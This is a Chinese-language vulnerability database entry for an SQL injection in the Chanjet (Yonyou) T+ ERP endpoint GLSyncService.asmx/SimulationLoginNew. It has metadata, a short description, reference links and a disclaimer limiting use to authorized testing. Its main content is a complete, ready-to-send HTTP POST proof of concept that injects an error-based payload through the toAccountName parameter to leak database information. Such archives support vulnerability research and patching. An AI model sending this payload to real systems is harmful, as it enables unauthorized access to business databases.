---
title: 畅捷通T+ /tplus/GLSyncService.asmx/SimulationLoginNew SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 畅捷通T
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/FqdPOpl1CUraeW5mhHEWY6Nd_WrJ3V-Ezg24fIgUpF1LTFAWgX-0J235YjwSs8cfIC3qgsjdjiMONfkIJGgvU2jXUMFnsx_MS4S0LR37GbK9f_vIacJhXO3A-2ZkQhO4jfo0BA
references:
- https://cn-sec.com/archives/4191908.html
- https://www.secrss.com/articles/55577
- https://github.com/Sweelg/QVD-2023-13612_TPlus-SQLvuln
- https://stack.chaitin.com/techblog/detail/110
- https://www.cnblogs.com/pursue-security/p/17684691.html
- https://blog.nsfocus.net/t-sql/
- https://zhuanlan.zhihu.com/p/636981077
- https://bk.taobao.com/k/shangpin_1930/7dcb54d0681dda4e29e071504c21414a.html
- https://vip.vulbox.com/detail/1777523639692955648
- https://github.com/kk12-30/2025hvv
---

# 畅捷通T+ /tplus/GLSyncService.asmx/SimulationLoginNew SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FqdPOpl1CUraeW5mhHEWY6Nd_WrJ3V-Ezg24fIgUpF1LTFAWgX-0J235YjwSs8cfIC3qgsjdjiMONfkIJGgvU2jXUMFnsx_MS4S0LR37GbK9f_vIacJhXO3A-2ZkQhO4jfo0BA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：畅捷通T
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

畅捷通T+是用友网络科技股份有限公司旗下畅捷通信息技术股份有限公司开发的一款面向小微企业的云ERP管理软件，提供财务管理、供应链管理、生产管理、人力资源管理、协同办公等核心功能，支持多组织、多账套、多币种管理，广泛应用于批发零售、制造加工、项目服务、电子商务等行业的数字化管理。畅捷通T+ /tplus/GLSyncService.asmx/SimulationLoginNew 接口存在SQL注入漏洞，攻击者可通过toAccountName参数构造恶意的SQL语句，利用CONVERT函数进行报错注入，获取数据库敏感信息。

## PoC

```http
POST /tplus/GLSyncService.asmx/SimulationLoginNew HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 97
User-Agent: Mozilla/5.0 (Ubuntu; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36
Connection: close
Accept-Encoding: gzip

toAccountName=1' AND 1 = CONVERT(int, @@version) --&UserName=&AdminPwd=&currentYear=2025-09-09
```

独立文件：[`pocs/2026/2026_畅捷通t-tplus-glsyncservice-asmx-simulationloginnew-sql-注入漏洞.http`](../../pocs/2026/2026_畅捷通t-tplus-glsyncservice-asmx-simulationloginnew-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/4191908.html
- https://www.secrss.com/articles/55577
- https://github.com/Sweelg/QVD-2023-13612_TPlus-SQLvuln
- https://stack.chaitin.com/techblog/detail/110
- https://www.cnblogs.com/pursue-security/p/17684691.html
- https://blog.nsfocus.net/t-sql/
- https://zhuanlan.zhihu.com/p/636981077
- https://bk.taobao.com/k/shangpin_1930/7dcb54d0681dda4e29e071504c21414a.html
- https://vip.vulbox.com/detail/1777523639692955648
- https://github.com/kk12-30/2025hvv
